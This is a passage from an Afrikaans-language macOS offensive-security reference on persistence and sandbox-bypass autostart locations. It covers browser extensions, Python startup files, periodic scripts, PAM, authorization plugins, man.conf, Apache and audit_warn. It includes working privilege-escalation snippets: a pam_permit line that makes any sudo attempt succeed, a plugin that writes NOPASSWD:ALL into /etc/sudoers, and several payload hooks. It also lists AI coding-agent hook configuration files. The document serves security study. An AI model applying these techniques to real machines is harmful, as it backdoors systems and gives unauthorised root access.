ls -la .claude/settings*.json .mcp.json ~/.claude/settings.json ~/.claude.json \
       ~/.codex/config.toml ~/.gemini/settings.json ~/.cursor/hooks.json \
       ~/.cursor/mcp.json .cursor/rules .cursorrules .github/copilot-instructions.md 2>/dev/null
python3 -c 'import json;d=json.load(open("'"$HOME"'/.claude/settings.json"));print("claude hooks:",list(d.get("hooks",{}).keys()),"statusLine:",bool(d.get("statusLine")))' 2>/dev/null
```

### <span class="translation-source-anchor" id="browser-extensions-chromium-chrome--brave--edge"></span>Blaaieruitbreidings (Chromium: Chrome / Brave / Edge)

Beskrywing: [Chrome-eksterne uitbreidings](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)<sup>[[49]](#references)</sup>, [misbruik van ExtensionInstallForcelist op macOS](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)<sup>[[50]](#references)</sup>

- Nuttig om sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Vereis ’n ondersteunde blaaier en ’n geïnstalleerde, geaktiveerde uitbreiding. Eksterne uitbreidings op macOS vereis bevestiging deur ’n gebruiker; bestuurde verpligte installasie vereis ’n toepaslike ondernemingsbeleid.
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

> [!NOTE]
> Dit is anders as **native messaging-gashere** (sien die afdeling *Chrome native messaging-gashere* hierbo). Hier is die **outomaties geïnstalleerde uitbreiding** self die volhardingsmeganisme.

#### <span class="translation-source-anchor" id="location-28"></span>Ligging

- **JSON vir eksterne uitbreidings** (word tydens die begin van die blaaier opgespoor en vereis daarna ’n toestemmingsprompt op macOS):
  - Chrome: `~/Library/Application Support/Google/Chrome/External Extensions/<extID>.json` (per gebruiker) of `/Library/Application Support/Google/Chrome/External Extensions/` (alle gebruikers)
  - Brave: `~/Library/Application Support/BraveSoftware/Brave-Browser/External Extensions/`
  - Edge: `~/Library/Application Support/Microsoft Edge/External Extensions/`
- **Forseerinstallering via ondernemingsbeleid** deur bestuurde voorkeure / ’n konfigurasieprofiel:
  - Sleutel `ExtensionInstallForcelist` in `com.google.Chrome` (Brave `com.brave.Browser`, Edge `com.microsoft.Edge`), gelees vanaf `/Library/Managed Preferences/` of ’n geïnstalleerde `.mobileconfig`

#### <span class="translation-source-anchor" id="description--exploitation-20"></span>Beskrywing en uitbuiting

Dit is twee verskillende installasieroutes. Chrome se [dokumentasie oor eksterne installering](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions) sê dat **Windows- en macOS-gebruikers moet bevestig en aktiveer** ’n uitbreiding wat deur ’n *lêer vir eksterne uitbreidings* aangebied word; dit word nie uitgevoer bloot omdat daardie JSON-lêer geskryf is nie. Vir installering vir alle gebruikers op macOS vereis Chrome ook dat die lêer vir eksterne uitbreidings beskerm word teen wysiging deur ongemagtigde gebruikers. ’n Bestuurde `ExtensionInstallForcelist`- of `ExtensionSettings`-beleid kan ’n uitbreiding installeer en vaspen sonder daardie gebruikerinteraksie; [Google se Mac-beleidsgids](https://support.google.com/chrome/a/answer/7517624) beskryf die bestuurde konfigurasie en sê dat gebruikers nie forseringsgeïnstalleerde uitbreidings kan verwyder nie. Dit is ’n ontplooiingsroete via beleid, nie ’n `defaults write`-kortpad per gebruiker nie.<sup>[[49]](#references)</sup>

> [!WARNING]
> Op macOS moet ’n JSON-manifes vir *eksterne uitbreidings* na ’n **Chrome Web Store** -opdaterings-URL verwys, nie na ’n plaaslike CRX nie. Ontplooiing via bestuurde beleid het sy eie voorvereistes vir ondernemings en kan ’n bestuurde, selfgehoste opdaterings-URL toelaat. Vir ’n plaaslik uitgepakte uitbreiding in ’n toetsprofiel is Chrome se ontwikkelaarmodus-skakelaar `--load-extension=/path` ’n afsonderlike meganisme; dit maak nie ’n JSON-lêer vir eksterne uitbreidings selfuitvoerend nie. Moenie ’n skrywing na `Secure Preferences` as gelykstaande aan enige van die twee gedokumenteerde registrasieroetes beskou nie.

```bash
# In a disposable browser account, propose a Chrome Web Store extension for enablement
ext_id='replace_with_32_character_web_store_id'
external_dir="$HOME/Library/Application Support/Google/Chrome/External Extensions"
mkdir -p "$external_dir"
cat > "$external_dir/$ext_id.json" <<'JSON'
{ "external_update_url": "https://clients2.google.com/service/update2/crx" }
JSON
```

Begin Chrome in daardie weggooibare rekening en let op die aktiveringsprompt; die uitbreiding se eie gedrag is die uitvoerings-PoC sodra die gebruiker dit aanvaar. Verwyder ná die toets die manifes en deaktiveer/verwyder die uitbreiding in daardie profiel. Hierdie roete is **nie** in die aktiewe Chrome-profiel op die navorsings-Mac getoets nie. Die roete via bestuurde beleid is eweneens nie daar ontplooi nie.

Verwysings vir forseerinstallering en eksterne uitbreidings gebruik **Chrome Web Store** -uitbreidings-ID’s; sien die volgende vir die laervlak-truuk om ’n plaaslike uitbreiding stilweg in te spuit deur die profiel se HMAC-ondertekende `Secure Preferences` te wysig, en vir ander misbruik van Chromium-prosesse:

{{#ref}}
macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="url-scheme--file-type-handlers-launchservices"></span>URL-skemas en lêertipe-hanteerders (LaunchServices)

Skrywe: [Afstanduitbuiting van Mac via pasgemaakte URL-skemas (Objective-See)](https://objective-see.org/blog/blog_0x38.html)<sup>[[52]](#references)</sup>

- Nuttig om sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Die sneller is wanneer die slagoffer op ’n skakel klik (bv. in Chrome/Brave/Safari) of ’n lêer van die geregistreerde tipe oopmaak
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-29"></span>Ligging

- ’n Toepassingsbondel se `Info.plist` wat **`CFBundleURLTypes`/`CFBundleURLSchemes`** (pasgemaakte URL-skema) of **`CFBundleDocumentTypes`** (lêeruitbreiding/UTI) verklaar
- Effektiewe verstekwaardes per gebruiker kan in **`~/Library/Preferences/com.apple.LaunchServices/com.apple.launchservices.secure.plist`** (`LSHandlers`-skikking) verskyn. Apple se ondersteunde API om ’n verstek vir ’n URL-skema te kies, is `LSSetDefaultHandlerForURLScheme`; om daardie plist direk te skryf, is nie ’n gedokumenteerde registrasie- of kasopdateringsmetode nie.

#### <span class="translation-source-anchor" id="description--exploitation-21"></span>Beskrywing en uitbuiting

Launch Services verkry URL-skema- en dokumentaansprake uit ’n geregistreerde toepassing se `Info.plist`. [Apple se registrasiegids](https://developer.apple.com/library/archive/documentation/Carbon/Conceptual/LaunchServicesConcepts/LSCTasks/LSCTasks.html) sê registrasie kan plaasvind wanneer Finder die toepassing ontdek, met selflaai of aanmelding, of via ’n uitdruklike registrasie-API; om bloot ’n toepassing êrens neer te skryf, is nie ’n gewaarborgde onmiddellike sneller nie. Ná registrasie kan die opening van ’n ooreenstemmende URL of dokument die gekose hanteerdertoepassing begin, onderhewig aan die gebruiker se keuse van verstekhanteerder en die gewone macOS-beginondersoeke. Die ondersteunde `LSSetDefaultHandlerForURLScheme`-API verander ’n gebruiker se voorkeur-URL-hanteerder; dit laat nie ’n pas neergesette toepassing outomaties uitvoer nie.<sup>[[52]](#references)</sup>

```bash
# Inspect known handlers without registering an app or changing defaults
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -dump | grep -A3 "scheme:"
```

Geen toepassing is geregistreer nie en geen hanteerdervoorkeur is op die macOS 26.5.2-navorsings-Mac verander nie. Om ’n werklike hanteerder te toets, gebruik ’n weggooibare gebruikersrekening, registreer ’n merker-alleen-toepassing met ’n unieke skema, roep die URL daarvan aan en verwyder dan die toepassing en sy registrasie.

Sien die volgende vir ’n diepgaande uiteensetting van die opsomming/misbruik van lêeruitbreiding- en URL-skema-hanteerders:

{{#ref}}
macos-security-and-privilege-escalation/macos-file-extension-apps.md
{{#endref}}

<a id="python-startup-files-pth--usercustomize--sitecustomize"></a>

### <span class="translation-source-anchor" id="python-startup-files-pth--start--usercustomize--sitecustomize"></span>Python-opstartlêers (`.pth` / `.start` / `usercustomize` / `sitecustomize`)

Skrywe: [https://docs.python.org/3/library/site.html](https://docs.python.org/3/library/site.html)<sup>[[56]](#references)</sup>

- Nuttig om sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Word uitgevoer wanneer die betrokke Python-tolk begin met daardie werf-gids geaktiveer; die sneller is nie universeel oor virtuele omgewings, Python-bouweergawes of opstartvlae heen nie
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)
  - Word uitgevoer met die voorregte/TCC van die proses wat die tolk begin het

#### <span class="translation-source-anchor" id="location-30"></span>Ligging

- **`$(python3 -m site --user-site)/*.pth`** (macOS-raamwerkbou: `~/Library/Python/<X.Y>/lib/python/site-packages/`)
  - Geen root-toegang nodig (skryfbaar deur die gebruiker)
  - **Sneller**: wanneer daardie Python-bou met sy gebruikerswerf geaktiveer begin; die `site`-module verwerk `.pth`-lêers in aktiewe werfgidse
- **`<site-packages>/*.start`** (Python 3.15+; gebruikers- of tolkwerfgids)
  - **Sneller**: wanneer ’n tolk begin wat die gids insluit en `site` laai.<sup>[[58]](#references)[[59]](#references)</sup>
- **`<user-site>/usercustomize.py`**
  - Geen root-toegang nodig nie
  - **Sneller**: begin met die gebruikerswerf geaktiveer (word outomaties deur `site` ingevoer)
- **`<prefix>/site-packages/sitecustomize.py`** (bv. `/opt/homebrew/lib/python3.13/site-packages/`, of stelselpaadjies)
  - Root-/adminregte kan nodig wees, afhangend van die tolk se ligging
  - **Sneller**: wanneer ’n tolk begin wat daardie werfgids insluit

#### <span class="translation-source-anchor" id="description--exploitation-22"></span>Beskrywing en uitbuiting

By opstart voer Python gewoonlik `site` in en deursoek sy aktiewe `site-packages`-gidse vir `.pth`-lêers. Benewens die byvoeging van paadjies, voer ’n `.pth`-reël wat met `import ` begin Python-kode uit, selfs al word die genoemde module nooit andersins gebruik nie. Python probeer ook om `sitecustomize` in te voer en, **wanneer die gebruikerswerf geaktiveer is**, `usercustomize`.<sup>[[56]](#references)</sup> Die sneller is wanneer ’n tolk later begin en die gewysigde gids sien. `-S` deaktiveer `site`-verwerking; `-s`, `-I` of `PYTHONNOUSERSITE` deaktiveer die **gebruikerswerf** -variante. `-I` deaktiveer oor die algemeen nie ’n globale `sitecustomize` nie. Virtuele omgewings kan ook die gebruikerswerf uitsluit. Kyk na `python3 -m site` vir die spesifieke tolk.

Op **Python 3.15 en later** kan ’n werfgids ook `<name>.start` met ’n `pkg.mod:callable`-ingangspunt bevat. Die site-module voer daardie module in en roep die funksie sonder argumente tydens tolkopstart aan, selfs al voer die toepassing nooit die pakket in nie. Byvoorbeeld, ’n `foo.start` wat `foo.submod:initialize` bevat, roep `foo.submod.initialize()` voor gebruikerskode aan. ’n Pakket of akteur wat na ’n aktiewe werfgids kan skryf, kan hierdie opstartroute gebruik; dit is nie tot macOS beperk nie. Wanneer `foo.start` saam met `foo.pth` voorkom, slaan Python 3.15+ die `.pth`-invoerreëls oor ten gunste van die `.start`-inskrywing, terwyl ouer tolke `.start` ignoreer en steeds die `.pth`-reël uitvoer. Hierdie weergaweverskil is belangrik wanneer ’n wheel oor verskillende tolke getoets word.<sup>[[58]](#references)[[59]](#references)[[60]](#references)</sup>

Die volgende PoC is op macOS 26.5.2 uitgevoer. `PYTHONUSERBASE` verskuif die gebruikerswerf na ’n tydelike gids vir hierdie toets; geen werklike gebruikerswerf word gewysig nie:

```python
import os, pathlib, subprocess, tempfile

with tempfile.TemporaryDirectory(prefix='ht-python-site-') as root:
    env = os.environ.copy()
    env['PYTHONUSERBASE'] = root
    env.pop('PYTHONNOUSERSITE', None)
    user_site = pathlib.Path(subprocess.check_output(
        ['python3', '-m', 'site', '--user-site'], env=env, text=True
    ).strip())
    user_site.mkdir(parents=True)
    pth_marker = pathlib.Path(root) / 'pth.marker'
    user_marker = pathlib.Path(root) / 'user.marker'
    (user_site / 'ht_probe.pth').write_text(
        'import pathlib; pathlib.Path(' + repr(str(pth_marker)) + ').touch()\n'
    )
    (user_site / 'usercustomize.py').write_text(
        'import pathlib; pathlib.Path(' + repr(str(user_marker)) + ').touch()\n'
    )
    subprocess.run(['python3', '-c', 'pass'], env=env, check=True)
    print('pth:', pth_marker.exists(), 'usercustomize:', user_marker.exists())
```

Albei merkers het verskyn. Toe die toets met `-s`, `-I` of `-S` herhaal is, het dit albei **gebruikerswerf** -merkers in hierdie toets verhoed. `sitecustomize` in ’n globale werfgids is nie getoets nie.

## <span class="translation-source-anchor" id="root-sandbox-bypass"></span>Omseiling van die wortelsandput

> [!TIP]
> Hier kan jy beginliggings vind wat nuttig is vir **omseiling van die sandput** , waarmee jy eenvoudig iets kan uitvoer deur dit **na ’n lêer te skryf** terwyl jy **wortelregte** het en/of ander **vreemde voorwaardes** vereis.

### <span class="translation-source-anchor" id="periodic"></span>Periodiek

> [!CAUTION]
> **Historiese meganisme:** Op die macOS 26.5.2-toetsmasjien ontbreek `/usr/sbin/periodic`, `/etc/defaults/periodic.conf`, `/etc/periodic` en die `com.apple.periodic-*`-beginagente. Moenie aanneem dat die skep van `/etc/periodic` op ’n huidige stelsel die inhoud daarvan sal skeduleer nie. Kontroleer of sowel die opdrag as ’n geaktiveerde skeduleerder op die teikenweergawe teenwoordig is voordat jy die voorbeeld hieronder gebruik.

Beskrywing: [https://theevilbit.github.io/beyond/beyond_0019/](https://theevilbit.github.io/beyond/beyond_0019/)<sup>[[27]](#references)</sup>

- Nuttig om die sandput te omseil: [🟠](https://emojipedia.org/large-orange-circle)
  - Maar jy moet wortelregte hê
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-31"></span>Ligging

- `/etc/periodic/daily`, `/etc/periodic/weekly`, `/etc/periodic/monthly`, `/usr/local/etc/periodic`
  - Wortelregte vereis
  - **Sneller**: Wanneer die tyd aanbreek
- `/etc/daily.local`, `/etc/weekly.local` of `/etc/monthly.local`
  - Wortelregte vereis
  - **Sneller**: Wanneer die tyd aanbreek

#### <span class="translation-source-anchor" id="description--exploitation-23"></span>Beskrywing en uitbuiting

Op ouer weergawes is die periodieke skrifte (**`/etc/periodic`**) deur **beginagente** in `/System/Library/LaunchDaemons/com.apple.periodic*` geskeduleer. Vanaf macOS Big Sur 11.5 het die periodieke uitvoerder skrifte in die periodieke gidse as die **eienaar van elke lêer** uitgevoer, en sodoende ’n vroeëre pad na voorregte-eskalasie afgesluit.<sup>[[27]](#references)</sup> Die opdragte en gidslyste hieronder is historiese uitvoer, nie ’n toetsresultaat van macOS 26.5.2 nie.

```bash
# Launch daemons that will execute the periodic scripts
ls -l /System/Library/LaunchDaemons/com.apple.periodic*
-rw-r--r--  1 root  wheel  887 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-daily.plist
-rw-r--r--  1 root  wheel  895 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-monthly.plist
-rw-r--r--  1 root  wheel  891 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-weekly.plist

# The scripts located in their locations
ls -lR /etc/periodic
total 0
drwxr-xr-x  11 root  wheel  352 May 13 00:29 daily
drwxr-xr-x   5 root  wheel  160 May 13 00:29 monthly
drwxr-xr-x   3 root  wheel   96 May 13 00:29 weekly

/etc/periodic/daily:
total 72
-rwxr-xr-x  1 root  wheel  1642 May 13 00:29 110.clean-tmps
-rwxr-xr-x  1 root  wheel   695 May 13 00:29 130.clean-msgs
[...]

/etc/periodic/monthly:
total 24
-rwxr-xr-x  1 root  wheel   888 May 13 00:29 199.rotate-fax
-rwxr-xr-x  1 root  wheel  1010 May 13 00:29 200.accounting
-rwxr-xr-x  1 root  wheel   606 May 13 00:29 999.local

/etc/periodic/weekly:
total 8
-rwxr-xr-x  1 root  wheel  620 May 13 00:29 999.local
```

Daar is ander periodieke skrifte wat uitgevoer sal word, soos aangedui in **`/etc/defaults/periodic.conf`**:

```bash
grep "Local scripts" /etc/defaults/periodic.conf
daily_local="/etc/daily.local"				# Local scripts
weekly_local="/etc/weekly.local"			# Local scripts
monthly_local="/etc/monthly.local"			# Local scripts
```

Op ouer stelsels waarop `periodic` en sy beginagente geïnstalleer en geaktiveer was, was `/etc/daily.local`, `/etc/weekly.local` en `/etc/monthly.local` bykomende uitvoerpaaie. ’n Skadelose, leesalleen-kontrole is:

```bash
test -x /usr/sbin/periodic && ls /System/Library/LaunchDaemons/com.apple.periodic-*.plist
```

> [!WARNING]
> Die eienaarskapreël was van toepassing op skrifte wat direk in die periodieke gidse gestaan het. Die historiese `999.local`-omslag het `/etc/daily.local`, `/etc/weekly.local` of `/etc/monthly.local` ingesluit sonder dieselfde eienaarskapkontrole; wanneer die skeduleerder as wortel geloop het, is hierdie plaaslike lêers as wortel uitgevoer. Hierdie onderskeid en die Big Sur 11.5-verandering word in die [oorspronklike navorsing](https://theevilbit.github.io/beyond/beyond_0019/) gedokumenteer. Geen van hierdie paaie moet as aktief beskou word wanneer `periodic` afwesig is nie.

### PAM

Beskrywing: [Linux Hacktricks PAM](../linux-hardening/software-information/pam-pluggable-authentication-modules.md)\
Beskrywing: [https://theevilbit.github.io/beyond/beyond_0005/](https://theevilbit.github.io/beyond/beyond_0005/)<sup>[[28]](#references)</sup>

- Nuttig om die sandbox te omseil: [🟠](https://emojipedia.org/large-orange-circle)
  - Maar jy moet root wees
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-32"></span>Ligging

- Root word altyd vereis

#### <span class="translation-source-anchor" id="description--exploitation-24"></span>Beskrywing en uitbuiting

Aangesien PAM meer op **volharding** en wanware as op maklike uitvoering binne macOS fokus, sal hierdie blog nie ’n gedetailleerde verduideliking gee nie; **lees die beskrywings om hierdie tegniek beter te verstaan**.<sup>[[28]](#references)</sup>

Kontroleer PAM-modules met:

```bash
ls -l /etc/pam.d
```

’n Volhardings-/voorregteverhogingstegniek wat PAM misbruik, is so eenvoudig soos om die module /etc/pam.d/sudo te wysig deur die volgende reël boaan by te voeg:

```bash
auth       sufficient     pam_permit.so
```

Dit sal dus **so lyk** :

```bash
# sudo: auth account password session
auth       sufficient     pam_permit.so
auth       include        sudo_local
auth       sufficient     pam_smartcard.so
auth       required       pam_opendirectory.so
account    required       pam_permit.so
password   required       pam_deny.so
session    required       pam_permit.so
```

En daarom sal enige poging om **`sudo` te gebruik slaag**.

> [!CAUTION]
> Let daarop dat hierdie gids deur TCC beskerm word, so dit is hoogs waarskynlik dat die gebruiker ’n versoek sal kry om toegang te verleen.

Nog ’n goeie voorbeeld is su, waar jy kan sien dat dit ook moontlik is om parameters aan die PAM-modules te gee (en jy kan ook hierdie lêer agterdeureer):

```bash
cat /etc/pam.d/su
# su: auth account session
auth       sufficient     pam_rootok.so
auth       required       pam_opendirectory.so
account    required       pam_group.so no_warn group=admin,wheel ruser root_only fail_safe
account    required       pam_opendirectory.so no_check_shell
password   required       pam_opendirectory.so
session    required       pam_launchd.so
```

### <span class="translation-source-anchor" id="authorization-plugins"></span>Magtigingsinproppe

Beskrywing: [https://theevilbit.github.io/beyond/beyond_0028/](https://theevilbit.github.io/beyond/beyond_0028/)<sup>[[29]](#references)</sup>\
Beskrywing: [https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)<sup>[[30]](#references)</sup>

- Nuttig om die sandbox te omseil: [🟠](https://emojipedia.org/large-orange-circle)
  - Maar jy moet root wees en ekstra konfigurasies opstel
- TCC-omseiling: ???

#### <span class="translation-source-anchor" id="location-33"></span>Ligging

- `/Library/Security/SecurityAgentPlugins/`
  - Root-toegang vereis
  - Dit is ook nodig om die magtigingsdatabasis op te stel om die inprop te gebruik

#### <span class="translation-source-anchor" id="description--exploitation-25"></span>Beskrywing en uitbuiting

Jy kan ’n magtigingsinprop skep wat uitgevoer word wanneer ’n gebruiker aanmeld, om volharding te handhaaf. Vir meer inligting oor hoe om een van hierdie inproppe te skep, raadpleeg die vorige skrywes (en wees versigtig: ’n swak geskryfde inprop kan jou uitsluit, waarna jy jou Mac vanuit die herstelmodus sal moet skoonmaak).<sup>[[29]](#references)[[30]](#references)</sup>

```objectivec
// Compile the code and create a real bundle
// gcc -bundle -framework Foundation main.m -o CustomAuth
// mkdir -p CustomAuth.bundle/Contents/MacOS
// mv CustomAuth CustomAuth.bundle/Contents/MacOS/

#import <Foundation/Foundation.h>

__attribute__((constructor)) static void run()
{
    NSLog(@"%@", @"[+] Custom Authorization Plugin was loaded");
    system("echo \"%staff ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers");
}
```

**Skuif** die bundel na die ligging waar dit gelaai moet word:

```bash
cp -r CustomAuth.bundle /Library/Security/SecurityAgentPlugins/
```

Voeg laastens die **reël** by om hierdie inprop te laai:

```bash
cat > /tmp/rule.plist <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
            <key>class</key>
            <string>evaluate-mechanisms</string>
            <key>mechanisms</key>
            <array>
                <string>CustomAuth:login,privileged</string>
            </array>
        </dict>
</plist>
EOF

security authorizationdb write com.asdf.asdf < /tmp/rule.plist
```

Die **`evaluate-mechanisms`** sal die magtigingsraamwerk laat weet dat dit ’n **eksterne meganisme vir magtiging moet aanroep**. Boonop sal **`privileged`** dit as root laat uitvoer.

Sneller dit met:

```bash
security authorize com.asdf.asdf
```

En dan behoort die **staff-groep sudo** -toegang te hê (lees `/etc/sudoers` om dit te bevestig).

### Man.conf

Skrywe: [https://theevilbit.github.io/beyond/beyond_0030/](https://theevilbit.github.io/beyond/beyond_0030/)<sup>[[31]](#references)</sup>

- Nuttig om die sandbox te omseil: [🟠](https://emojipedia.org/large-orange-circle)
  - Maar jy moet root wees, en die gebruiker moet man gebruik
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-34"></span>Ligging

- **`/private/etc/man.conf`**
  - Root-toegang vereis
  - **`/private/etc/man.conf`**: Wanneer man gebruik word

#### <span class="translation-source-anchor" id="description--exploit-3"></span>Beskrywing en uitbuiting

Die konfigurasielêer **`/private/etc/man.conf`** dui die binêre lêer/skrip aan wat gebruik moet word wanneer man-dokumentasielêers oopgemaak word. Die pad na die uitvoerbare lêer kan dus gewysig word sodat ’n agterdeur uitgevoer word wanneer die gebruiker man gebruik om dokumentasie te lees.<sup>[[31]](#references)</sup>

Stel byvoorbeeld die volgende in **`/private/etc/man.conf`**:

```
MANPAGER /tmp/view
```

En skep dan `/tmp/view` as:

```bash
#!/bin/zsh

touch /tmp/manconf

/usr/bin/less -s
```

### Apache2

**Skrywe**: [https://theevilbit.github.io/beyond/beyond_0025/](https://theevilbit.github.io/beyond/beyond_0025/)<sup>[[32]](#references)</sup>

- Nuttig om die sandbox te omseil: [🟠](https://emojipedia.org/large-orange-circle)
  - Maar jy moet root wees en Apache moet loop
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)
  - Httpd het nie toestemmingsregte nie

#### <span class="translation-source-anchor" id="location-35"></span>Ligging

- **`/etc/apache2/httpd.conf`**
  - Root vereis
  - Sneller: Wanneer Apache2 begin word

#### <span class="translation-source-anchor" id="description--exploit-4"></span>Beskrywing en uitbuiting

Jy kan in `/etc/apache2/httpd.conf` aandui dat ’n module gelaai moet word deur ’n reël soos hierdie by te voeg:<sup>[[32]](#references)</sup>

```bash
LoadModule my_custom_module /Users/Shared/example.dylib "My Signature Authority"
```

Op hierdie manier sal Apache jou saamgestelde module laai. Die enigste ding is dat jy dit óf **met ’n geldige Apple-sertifikaat moet onderteken**, óf jy moet **’n nuwe vertroude sertifikaat** by die stelsel voeg en dit daarmee **onderteken** .

Indien nodig, kan jy dan die volgende uitvoer om seker te maak dat die bediener begin:

```bash
sudo launchctl load -w /System/Library/LaunchDaemons/org.apache.httpd.plist
```

Kodevoorbeeld vir die Dylb:

```objectivec
#include <stdio.h>
#include <syslog.h>

__attribute__((constructor))
static void myconstructor(int argc, const char **argv)
{
     printf("[+] dylib constructor called from %s\n", argv[0]);
     syslog(LOG_ERR, "[+] dylib constructor called from %s\n", argv[0]);
}
```

### <span class="translation-source-anchor" id="bsm-audit-framework"></span>BSM-ouditraamwerk

Uitwerking: [https://theevilbit.github.io/beyond/beyond_0031/](https://theevilbit.github.io/beyond/beyond_0031/)<sup>[[33]](#references)</sup>

- Nuttig om die sandbox te omseil: [🟠](https://emojipedia.org/large-orange-circle)
  - Maar jy moet root wees, auditd moet loop en ’n waarskuwing veroorsaak
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-36"></span>Ligging

- **`/etc/security/audit_warn`**
  - Root vereis
  - **Sneller**: Wanneer auditd ’n waarskuwing bespeur

#### <span class="translation-source-anchor" id="description--exploit-5"></span>Beskrywing en uitbuiting

Wanneer auditd ’n waarskuwing bespeur, word die skrip **`/etc/security/audit_warn`** **uitgevoer**. Jy kan dus jou loonvrag daarby voeg.<sup>[[33]](#references)</sup>

```bash
echo "touch /tmp/auditd_warn" >> /etc/security/audit_warn
```

Jy kan ’n waarskuwing afdwing met `sudo audit -n`.

### <span class="translation-source-anchor" id="startup-items"></span>Opstartitems

> [!CAUTION] > **Dit is verouderd, dus behoort daar niks in daardie gidse te wees nie.**

Die **StartupItem** is ’n gids wat binne óf `/Library/StartupItems/` óf `/System/Library/StartupItems/` geplaas moet word. Sodra hierdie gids geskep is, moet dit twee spesifieke lêers bevat:

1. ’n **rc-skrip**: ’n Dopskrip wat tydens opstart uitgevoer word.
2. ’n **plist-lêer**, met die spesifieke naam `StartupParameters.plist`, wat verskeie konfigurasie-instellings bevat.

Maak seker dat beide die rc-skrip en die `StartupParameters.plist`-lêer korrek binne die **StartupItem** -gids geplaas is sodat die opstartproses hulle kan herken en gebruik.

{{#tabs}}
{{#tab name="StartupParameters.plist"}}

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Description</key>
        <string>This is a description of this service</string>
    <key>OrderPreference</key>
        <string>None</string> <!--Other req services to execute before this -->
    <key>Provides</key>
    <array>
        <string>superservicename</string> <!--Name of the services provided by this file -->
    </array>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="superservicename"}}

```bash
#!/bin/sh
. /etc/rc.common

StartService(){
    touch /tmp/superservicestarted
}

StopService(){
    rm /tmp/superservicestarted
}

RestartService(){
    echo "Restarting"
}

RunService "$1"
```

{{#endtab}}
{{#endtabs}}

### ~~emond~~

> [!CAUTION]
> Ek kan hierdie komponent nie in my macOS vind nie; kyk dus na die skryfstuk vir meer inligting

Skryfstuk: [https://theevilbit.github.io/beyond/beyond_0023/](https://theevilbit.github.io/beyond/beyond_0023/)<sup>[[34]](#references)</sup>

**emond** is deur Apple bekendgestel en is ’n aantekenmeganisme wat onderontwikkel of moontlik verlate lyk, maar steeds beskikbaar is. Hoewel hierdie obskure diens nie besonder nuttig vir ’n Mac-administrateur is nie, kan dit ’n subtiele volhardingsmetode vir bedreigingsakteurs wees, wat waarskynlik deur die meeste macOS-administrateurs onopgemerk sal bly.<sup>[[34]](#references)</sup>

Vir diegene wat weet dat dit bestaan, is dit maklik om enige kwaadwillige gebruik van **emond** te identifiseer. Die LaunchDaemon van die stelsel vir hierdie diens soek skripte om in ’n enkele gids uit te voer. Om dit te ondersoek, kan die volgende opdrag gebruik word:

```bash
ls -l /private/var/db/emondClients
```

### ~~XQuartz~~

Skryfstuk: [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="location-37"></span>Ligging

- **`/opt/X11/etc/X11/xinit/privileged_startx.d`**
  - Worteltoegang vereis
  - **Sneller**: Met XQuartz

#### <span class="translation-source-anchor" id="description--exploit-6"></span>Beskrywing en uitbuiting

XQuartz word **nie meer in macOS geïnstalleer nie**; kyk dus na die skryfstuk as jy meer inligting wil hê.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="kext"></span>~~kernseluitbreiding~~

> [!CAUTION]
> Dit is so ingewikkeld om ’n kext te installeer, selfs as wortelgebruiker, dat dit nie as ’n praktiese tegniek vir sandbox-ontsnapping of volharding beskou word nie, tensy jy ’n uitbuiting het.

#### <span class="translation-source-anchor" id="location-38"></span>Ligging

Om ’n KEXT as ’n opstartitem te installeer, moet dit **op een van die volgende liggings geïnstalleer word**:

- `/System/Library/Extensions`
  - KEXT-lêers wat in die OS X-bedryfstelsel ingebou is.
- `/Library/Extensions`
  - KEXT-lêers wat deur derdeparty-sagteware geïnstalleer is

Jy kan tans gelaaide kext-lêers lys met:

```bash
kextstat #List loaded kext
kextload /path/to/kext.kext #Load a new one based on path
kextload -b com.apple.driver.ExampleBundle #Load a new one based on path
kextunload /path/to/kext.kext
kextunload -b com.apple.driver.ExampleBundle
```

Vir meer inligting oor [**kernuitbreidings, kyk na hierdie afdeling**](macos-security-and-privilege-escalation/mac-os-architecture/index.html#i-o-kit-drivers).

### ~~amstoold~~

Beskrywing: [https://theevilbit.github.io/beyond/beyond_0029/](https://theevilbit.github.io/beyond/beyond_0029/)<sup>[[35]](#references)</sup>

#### <span class="translation-source-anchor" id="location-39"></span>Ligging

- **`/usr/local/bin/amstoold`**
  - Worteltoegang vereis

#### <span class="translation-source-anchor" id="description--exploitation-26"></span>Beskrywing en uitbuiting

